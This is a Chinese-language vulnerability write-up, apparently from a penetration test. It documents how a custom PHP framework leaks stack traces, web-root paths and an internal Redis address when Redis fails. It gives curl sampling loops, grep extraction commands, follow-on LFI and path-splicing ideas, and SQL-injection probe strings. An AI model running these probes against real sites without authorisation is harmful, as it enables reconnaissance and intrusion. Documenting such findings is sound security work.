# 自研 PHP 框架（amwebsite）Redis 异常未捕获 → 堆栈/绝对路径泄露

## 原理
生产环境 `display_errors=On` 且未注册顶层异常处理器；后端 Redis(127.0.0.1:6379) 出现
连接失败（`Cannot assign requested address`），`RedisException` 冒泡到顶层被 PHP 原生打印，
**以 HTTP 200** 返回完整 Stack trace 到公网。CDN 与监控不易触发告警。

## 泄露面
- web 根绝对路径：`/www/wwwroot/site/`
- 框架目录 / 类文件 / 行号（8 层调用栈，可直接推断入口控制器与缓存层）
- 内网 Redis 地址端口 `127.0.0.1:6379`（`Cannot assign requested address` = 端口耗尽/TIME_WAIT/Redis 短时不可用）
- 缓存 key 前缀与 TTL（`set(..., 3600)`）
- 序列化站点配置片段（`a:18:{s:7:"site...`）

## 复现

### 1) 故障窗口采样
```bash
# 间隔 1s 采样 12 次，命中窗口时会返回极小体（本例 1079B）
for i in $(seq 1 12); do
 curl -s -o /dev/null -w "%{size_download}\n" -A "$ARTEX_UA" https://<TARGET>/
 sleep 1
done
```
判据：出现与正常首页（几十~几百 KB）明显不同的极小体 → 命中；命中率实测 3/12 ≈ 25%。

### 2) 取正文验证
```bash
curl -s -A "$ARTEX_UA" https://<TARGET>/ | head -40
# 期望含 Fatal error + Uncaught RedisException
```

### 3) 情报提取
```bash
curl -s -A "$ARTEX_UA" https://<TARGET>/ \
 | grep -oE '/[A-Za-z0-9_./-]+\.php:[0-9]+' # 全部绝对路径+行号
curl -s -A "$ARTEX_UA" https://<TARGET>/ \
 | grep -oE "connect\('[0-9.]+', [0-9]+\)" # 内网 Redis 地址端口
```

### 4) 组合利用方向
- 拿到的绝对路径直接喂 LFI / 任意文件读取 / 日志包含路径探测
- nginx 把不存在的 .php 直接交 php-fpm：`GET /core/framework/cache/cache.redis.php`
 → `HTTP 404, 16B "File not found."`（FastCGI 分层特征），可配合 fastcgi_split_path_info
 做 SCRIPT_FILENAME 拼接尝试
- display_errors 开着，后续其它 warning/notice 也可能带出 SQL / 变量

### 5) 路由面：无扩展名路径统一回落 index.php（追加实测）
```bash
curl -sS -A "$ARTEX_UA" -o /dev/null -w "%{http_code} %{size_download}\n" https://<TARGET>/admin
# 200 1079 —— 与 /index.php 同体，说明 /admin 是 index.php 的路由，不是独立目录
curl -sS -A "$ARTEX_UA" -o /dev/null -w "%{http_code} %{size_download}\n" https://<TARGET>/index.php
# 健康态 200 237143（基线）；故障态 200 1079（异常页）
```
判据：同一 URL 在 Redis 可用时 237143B 正常首页、不可用时 1079B 异常页 → **运行时状态差分**，不是固定页面。
因此探测可简化为「size_download < 4096 即命中」，比逐次 grep 更省；且 /admin、/index.php 及任意无扩展名路由都能采到同一异常，等价可用。

## 实测原文（1079B，HTTP/2 200）
```
<br />
<b>Fatal error</b>: Uncaught RedisException: Cannot assign requested address in /www/wwwroot/site/
Stack trace:
#0 /www/wwwroot/site/): Redis->connect('127.0.0.1', 6379)
#1 /www/wwwroot/site/): CacheRedis->init_master
#2 /www/wwwroot/site/): CacheRedis->set('f37a3ba50e28070...', 'a:18:{s:7:"site...', '', 3600)
#3 /www/wwwroot/site/): wcache('f37a3ba50e28070...', Array, '', 3600)
#4 /www/wwwroot/site/): Controller->setCacheData('f37a3ba50e28070...', Array, 3600)
#5 /www/wwwroot/site/): indexController->__construct
#6 /www/wwwroot/site/): Base::control
#7 /www/wwwroot/site/): Base::run
#8 {main}
 thrown in <b>/www/wwwroot/site/ on line <b>29</b><br />
```
响应头：`content-type: text/html; charset=UTF-8` / `set-cookie: PHPSESSID=XXXXXXXXXXXXXXXXXXXXXXXXXX

## 失败常见原因
1. 采样期 Redis 正常 → 全是正常首页，拉长观察窗口（分钟级）
2. display_errors=Off 或前端统一异常兜底 → 只回 500/自定义错误页，无堆栈
3. CDN/WAF 拦截或限速 → 换真实浏览器 UA、单线程、间隔 ≥1s

## 参数面排除（说明泄露仅来自框架异常，不是参数注入）
`/info/2'`、`/info/2`、`/info/2%20and%201=1`、`/info/2%20and%201=2`、`/info/2%20and%20sleep(3)`
全部 HTTP 200、body 均 4046 字节、title 一致。
